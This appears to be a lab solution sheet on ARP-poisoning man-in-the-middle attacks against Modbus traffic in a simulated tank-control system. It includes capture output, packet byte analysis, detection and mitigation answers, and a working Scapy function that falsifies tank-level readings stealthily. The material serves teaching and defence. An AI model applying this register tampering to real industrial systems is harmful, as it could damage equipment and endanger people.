# Lab 7 Solutions — Man-in-the-Middle

## Task 7.1 — ARP Table Before Attack

```
$ arp -n
Address          HWtype  HWaddress           Flags Mask  Iface
192.168.10.10    ether   02:42:c0:a8:0a:0a   C           eth0
192.168.10.50    ether   02:42:c0:a8:0a:32   C           eth0
192.168.10.1     ether   02:42:ab:cd:ef:01   C           eth0
```

## Task 7.2 — Pre-MitM Capture Analysis

```
$ tcpdump -r /tmp/before_mitm.pcap -n | head -10

14:23:01 192.168.10.50.12345 > 192.168.10.10.502: Flags [P.] seq 1:13 ...
14:23:01 192.168.10.10.502 > 192.168.10.50.12345: Flags [P.] seq 1:13 ...
14:23:01.5 192.168.10.50.12345 > 192.168.10.10.502: Flags [P.] ...
```

Pattern: 2 packets every 500ms (one write + one response).
Source is always 192.168.10.50 (simulator) writing to 192.168.10.10 (PLC).

## Task 7.3 — MitM Intercept Output

```
Attacker MAC:  02:42:c0:a8:0a:64
PLC MAC:       02:42:c0:a8:0a:0a
Sim MAC:       02:42:c0:a8:0a:32

[+] IP forwarding enabled
[*] ARP poisoning active

  #      Source → Dest                 Operation
  ------------------------------------------------------------
     1   192.168.10.50 → 192.168.10.10 FC16  start_addr=0  count=2  HR0(level)=487(48.7%)
     2   192.168.10.10 → 192.168.10.50 FC16 response
     3   192.168.10.40 → 192.168.10.10 FC3  addr=0  count=10
     4   192.168.10.10 → 192.168.10.40 FC3 response
```

Traffic continues flowing correctly (IP forwarding is on).
Attacker can read all sensor values in plaintext from FC16 write packets.

## Task 7.4 — Modify Mode Output

```
[*] MODIFY MODE: Replacing real level with 950 (95%) in HR0 writes

  [MODIFY] HR0: 487 (48%) → 950 (95%)
  [MODIFY] HR0: 488 (48%) → 950 (95%)
  ...
```

After ~200ms (2 PLC scans), live monitor shows:
```
HR0   tank_level    950     95.0%
HR2   pump_1_cmd    0       OFF     ← pump stopped (level > sp_high=800)
HR4   alarm_high    0       OK      ← no alarm (950 < 900? No! 950 > 900)
```

Wait — alarm_high fires at > 900. HR0=950 → alarm_high=1. 
So FUXA would show: tank at 95%, pump OFF, HIGH ALARM.
Operator sees high alarm, may perform an emergency drain — while real tank is actually at 48%.

## Task 7.5 — Drop Writes

With `--drop-writes`:
- HR0 (tank_level) freezes at the last-received value
- HR9 (scan_counter) continues incrementing (PLC still running)
- PLC acts on stale sensor data indefinitely

This is a "sensor blackout" attack — more subtle than spoofing.

## Task 7.6 — Wireshark Analysis

In Wireshark with filter `modbus`:

FC16 Write Multiple Registers packet structure (bytes shown):
```
00 01 00 00 00 0B 01 10 00 00 00 02 04 01 E7 00 2D
|------MBAP------|UId|FC|--Addr--|Count|BtCnt|--Reg0--|Reg1|

MBAP: TID=0x0001, Proto=0x0000, Len=0x000B
FC:   0x10 = Write Multiple Registers
Addr: 0x0000 = HR0 (start address)
Cnt:  0x0002 = 2 registers
BtCnt:0x04   = 4 bytes of data
Reg0: 0x01E7 = 487 = real level (48.7%)
Reg1: 0x002D = 45  = flow rate
```

Modified packet (after MitM):
```
Reg0: 0x03B6 = 950 = injected fake level (95.0%)
```

The modification is visible: byte offset 13-14 changed from `01 E7` to `03 B6`.

## ARP Table After Restore

```
$ arp -n
Address          HWtype  HWaddress           Flags Mask  Iface
192.168.10.10    ether   02:42:c0:a8:0a:0a   C           eth0  ← PLC's real MAC
192.168.10.50    ether   02:42:c0:a8:0a:32   C           eth0  ← Sim's real MAC
```

## Discussion Answers

1. **Detection:**
   - **DAI (Dynamic ARP Inspection):** Managed switches maintain a DHCP snooping table of
     IP→MAC bindings. Gratuitous ARP replies that don't match are dropped.
   - **arpwatch:** Unix daemon that logs ARP changes. Alert: "MAC address changed for 192.168.10.10"
   - OT networks: Often unmanaged switches, no DAI. Major gap.

2. **With TLS encryption:**
   - Packets are still intercepted (attacker is in the path)
   - Content is ciphertext — can't read level values
   - Can't modify without breaking the HMAC/signature
   - Downgrade attack: if TLS version negotiation is weak, attacker might force TLS 1.0
   - With proper TLS: MitM is reduced to DoS (drop packets) only

3. **802.1X port authentication:**
   - Each switch port requires the device to authenticate (EAP/RADIUS)
   - Attacker's machine would not be allowed to connect to the switch port
   - Prevents insertion of attacker device into the network segment
   - Doesn't prevent ARP spoofing once the attacker IS on the network

4. **Why MitM over direct write?**
   - Direct Modbus write: logged in IDS as FC16 from unexpected source
   - MitM: traffic appears to come from 192.168.10.50 (legitimate simulator)
   - IDS rule "FC16 from unexpected source" won't trigger
   - More stealthy — attacker maintains persistent access without generating alerts
   - Real-world: INDUSTROYER used protocol-native commands to appear legitimate

## Advanced Exercise Solution

Modify the `maybe_modify` function in `07_mitm.py`:

```python
def maybe_modify(pkt):
    if not pkt.haslayer(Raw):
        return pkt, False
    raw = bytearray(pkt[Raw].load)
    if len(raw) < 15 or raw[7] != 0x10:
        return pkt, False
    addr = struct.unpack(">H", bytes(raw[8:10]))[0]
    if addr != 0:
        return pkt, False
    orig = struct.unpack(">H", bytes(raw[13:15]))[0]
    
    # Only modify if level < 300 (rising phase — tank filling)
    if orig >= 300:
        return pkt, False  # Don't touch if already high
    
    fake = 950  # Make PLC think tank is full → stop pump
    raw[13:15] = struct.pack(">H", fake)
    pkt[Raw].load = bytes(raw)
    del pkt[IP].len; del pkt[IP].chksum; del pkt[TCP].chksum
    return pkt, True
```

Effect: When the tank is below 30%, the attacker fakes a full tank.
Pump stops. Tank drains further. When level > 30%, attack is inactive.
Result: Tank oscillates between 0-30% — chronically under-filled.
Very hard to attribute — looks like a noisy level sensor.
